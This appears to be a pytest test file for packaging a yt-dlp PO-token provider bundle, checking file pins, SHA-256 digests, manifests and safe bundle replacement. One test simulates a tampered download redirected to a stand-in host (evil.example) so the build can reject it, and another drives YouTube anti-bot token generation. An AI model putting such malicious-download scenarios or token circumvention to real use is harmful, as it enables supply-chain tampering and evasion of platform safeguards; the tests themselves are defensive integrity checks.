    page = "<script>window.ytAtR = %s;</script>" % json.dumps(json.dumps({"bgChallenge": GOOD_CHALLENGE}))
    report, loaded = app.run("PAGE = " + repr(page) + """
import json
import main
assert main.POT.ensure_running()
settings = main.youtube_extractor_args()["youtubepot-bgutilhttp"]
with main._guarded_youtube_dl({"quiet": True}) as ydl:
    from yt_dlp.extractor.youtube.pot._registry import _pot_providers
    from yt_dlp.extractor.youtube.pot.provider import PoTokenContext, PoTokenRequest
    from yt_dlp.utils.networking import HTTPHeaderDict

    class Logger:
        def __getattr__(self, _name):
            return lambda *args, **kwargs: None

    provider = next(c for c in _pot_providers.value.values() if c.PROVIDER_NAME == "bgutil:http")
    plugin = provider(ie=ydl.get_info_extractor("Youtube"), logger=Logger(), settings=settings)
    response = plugin._real_request_pot(PoTokenRequest(
        context=PoTokenContext.GVS, innertube_context={"client": {"clientName": "WEB"}},
        innertube_host="www.youtube.com", session_index=None, player_url=None,
        is_authenticated=False, video_webpage=PAGE, internal_client_name="web",
        visitor_data="visitor", data_sync_id=None, video_id="dQw4w9WgXcQ",
        request_cookiejar=ydl.cookiejar, request_proxy=None, request_headers=HTTPHeaderDict(),
        request_timeout=10, request_source_address=None, request_verify_tls=True,
        bypass_cache=False))
main.POT.stop()
print(json.dumps(response.po_token))
""")
    assert (report, loaded) == ("POT", [])


def test_plugin_allowlist_is_the_same_in_the_app_and_the_bundle():
    assert main.POT_PLUGIN_FILES == prepare_bundle.PLUGIN_FILES
    assert ("plugin", "bgutil", *main.POT_PLUGIN_PACKAGE[1:]) == prepare_bundle.PLUGIN_PACKAGE.parts


# ----------------------------- 번들 빌드 -----------------------------

@pytest.fixture
def built(tmp_path, monkeypatch) -> Path:
    """네트워크 없이 만든, 검증을 통과하는 완전한 번들."""
    root = tmp_path / "bundle"
    build = root / "server/build"
    build.mkdir(parents=True)
    for name in (*prepare_bundle.FORBIDDEN_SERVER_FILES, "session_manager.js"):
        (build / name).write_text("upstream", encoding="utf-8")
    (build / "utils.js").write_text('export const VERSION = "1.3.1";', encoding="utf-8")
    (root / "node.exe").write_bytes(b"MZ node")
    (root / "NODE-LICENSE.txt").write_text("license", encoding="utf-8")
    server = root / "server"
    (server / "BGUTIL-LICENSE-GPL-3.0.txt").write_text("license", encoding="utf-8")
    (server / "package.json").write_text('{"version":"1.3.1"}', encoding="utf-8")
    (server / "package-lock.json").write_text(json.dumps({"packages": {
        "": {}, "node_modules/axios": {"version": "1.0.0"},
        "node_modules/typescript": {"version": "5.0.0", "dev": True}}}), encoding="utf-8")
    (server / "node_modules/axios").mkdir(parents=True)
    (server / "node_modules/axios/package.json").write_text('{"version":"1.0.0"}', encoding="utf-8")
    (server / "node_modules/@swc").mkdir()
    plugin = root.joinpath(*prepare_bundle.PLUGIN_PACKAGE.parts)
    plugin.mkdir(parents=True)
    for name in prepare_bundle.PLUGIN_FILES:
        (plugin / name).write_text(name, encoding="utf-8")

    def digest(path):
        return hashlib.sha256(path.read_bytes()).hexdigest()
    monkeypatch.setattr(prepare_bundle, "NODE_EXE_SHA256", digest(root / "node.exe"))
    monkeypatch.setattr(prepare_bundle, "SERVER_LOCK_SHA256", digest(server / "package-lock.json"))
    monkeypatch.setattr(prepare_bundle, "PLUGIN_FILES",
                        {name: digest(plugin / name) for name in prepare_bundle.PLUGIN_FILES})
    prepare_bundle.harden_server(root)
    _record(root)
    return root


def _record(root: Path) -> None:
    prepare_bundle.write_manifest(root, prepare_bundle._load_release_lock(prepare_bundle.BUNDLE_LOCK))


def test_bundle_replaces_the_upstream_entrypoint(built):
    prepare_bundle.verify_hardened_bundle(built)
    assert sorted(path.name for path in (built / "server/build").iterdir()) == [
        "session_manager.js", "ssak_guard.js", "utils.js"]


@pytest.mark.parametrize("name", prepare_bundle.REQUIRED_FILES)
def test_bundle_with_a_missing_file_is_rejected(built, name):
    (built / name).unlink()
    _record(built)
    with pytest.raises(RuntimeError, match="필수 파일 누락"):
        prepare_bundle.verify_hardened_bundle(built)


@pytest.mark.parametrize("name,content", [
    ("server/build/main.js", "x"),
    ("server/build/ssak_guard.js", "x"),
    ("server/node_modules/typescript/package.json", '{"version":"5.0.0"}'),
    ("server/node_modules/axios/package.json", '{"version":"1.0.1"}'),
    ("server/node_modules/left-pad/package.json", '{"version":"1.0.0"}'),
    ("server/package.json", '{"version":"1.3.2"}'),
    ("server/build/utils.js", 'export const VERSION = "1.3.2";'),
    ("server/package-lock.json", '{"packages":{}}'),
    ("node.exe", "MZ other"),
    ("plugin/bgutil/yt_dlp_plugins/extractor/getpot_bgutil_script.py", "x"),
    ("plugin/bgutil/yt_dlp_plugins/extractor/getpot_bgutil_http.py", "x"),
    ("plugin/yt_dlp_plugins/extractor/getpot_bgutil_http.py", "getpot_bgutil_http.py"),
])
def test_bundle_that_differs_from_the_pins_is_rejected_even_with_a_fresh_record(built, name, content):
    path = built / name
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(content, encoding="utf-8")
    _record(built)                          # 조립 기록까지 새로 써도 고정값 검사에서 막힌다
    with pytest.raises(RuntimeError):
        prepare_bundle.verify_hardened_bundle(built)


def test_bundle_must_match_its_record_and_lock(built, tmp_path):
    (built / "server/build/session_manager.js").write_text("local edit", encoding="utf-8")
    with pytest.raises(RuntimeError, match="조립 기록과 다릅니다"):
        prepare_bundle.verify_hardened_bundle(built)
    _record(built)
    (built / "server/stray.txt").write_text("x", encoding="utf-8")
    with pytest.raises(RuntimeError, match="stray.txt"):
        prepare_bundle.verify_hardened_bundle(built)
    (built / "server/stray.txt").unlink()
    prepare_bundle.verify_hardened_bundle(built)

    other = {**json.loads(prepare_bundle.BUNDLE_LOCK.read_text(encoding="utf-8")), "bgutil_commit": "0" * 40}
    lock = tmp_path / "other-lock.json"
    lock.write_text(json.dumps(other), encoding="utf-8")
    with pytest.raises(RuntimeError, match="다른 release lock"):
        prepare_bundle.verify_hardened_bundle(built, lock)
    (built / prepare_bundle.MANIFEST_NAME).unlink()
    with pytest.raises(RuntimeError, match="조립 기록"):
        prepare_bundle.verify_hardened_bundle(built)


def test_replacing_a_bundle_leaves_no_old_files(built, tmp_path):
    dest = tmp_path / "potprovider"
    (dest / "server").mkdir(parents=True)
    (dest / "server/old.js").write_text("old", encoding="utf-8")
    prepare_bundle.replace_bundle(built, dest)
    prepare_bundle.verify_hardened_bundle(dest)
    assert not (dest / "server/old.js").exists() and not built.exists()


def test_failed_swap_restores_the_previous_bundle(built, tmp_path, monkeypatch):
    dest = tmp_path / "potprovider"
    dest.mkdir()
    (dest / "keep.txt").write_text("old", encoding="utf-8")
    original = os.replace

    def replace(source, target):
        if Path(source) == built:
            raise OSError("disk error")
        original(source, target)
    monkeypatch.setattr(prepare_bundle.os, "replace", replace)
    with pytest.raises(OSError):
        prepare_bundle.replace_bundle(built, dest)
    assert (dest / "keep.txt").read_text(encoding="utf-8") == "old"


class _Download(io.BytesIO):
    headers: dict = {}

    def __init__(self, blob, url):
        super().__init__(blob)
        self._url = url

    def geturl(self):
        return self._url


@pytest.mark.parametrize("failure,message", [
    ("offline", "offline"), ("wrong-bytes", "SHA-256"), ("redirect", "redirect")])
def test_a_failed_build_changes_neither_the_old_bundle_nor_the_lock(
        tmp_path, monkeypatch, capsys, failure, message):
    dest = tmp_path / "potprovider"
    dest.mkdir()
    (dest / "keep.txt").write_text("old", encoding="utf-8")
    work = tmp_path / "work"
    for name, value in {"DEST": dest, "WORK": work, "STAGING": work / "bundle",
                        "BUILD_TOOLCHAIN": work / "tool", "BUILD_SOURCE": work / "src"}.items():
        monkeypatch.setattr(prepare_bundle, name, value)

    def urlopen(*args, **kwargs):
        if failure == "offline":
            raise OSError("offline")
        return _Download(b"PK tampered", "https://evil.example/node.zip" if failure == "redirect"
                         else prepare_bundle.NODE_ZIP_URL)
    monkeypatch.setattr(prepare_bundle.urllib.request, "urlopen", urlopen)
    monkeypatch.setattr(sys, "argv", ["prepare_bundle.py", "--release-lock", str(prepare_bundle.BUNDLE_LOCK)])
    locked = prepare_bundle.BUNDLE_LOCK.read_bytes()
    assert prepare_bundle.main() == 1
    assert message in capsys.readouterr().err
    assert [path.name for path in dest.iterdir()] == ["keep.txt"] and not work.exists()
    assert prepare_bundle.BUNDLE_LOCK.read_bytes() == locked


def test_app_ignores_a_bundle_without_the_guard_entrypoint(tmp_path, monkeypatch):
    old = tmp_path / "potprovider"
    (old / "server/build").mkdir(parents=True)
    (old / "node.exe").touch()
    (old / "server/build/main.js").touch()
    monkeypatch.setattr(main, "__file__", str(tmp_path / "main.py"))
    assert main.potprovider_dir() is None
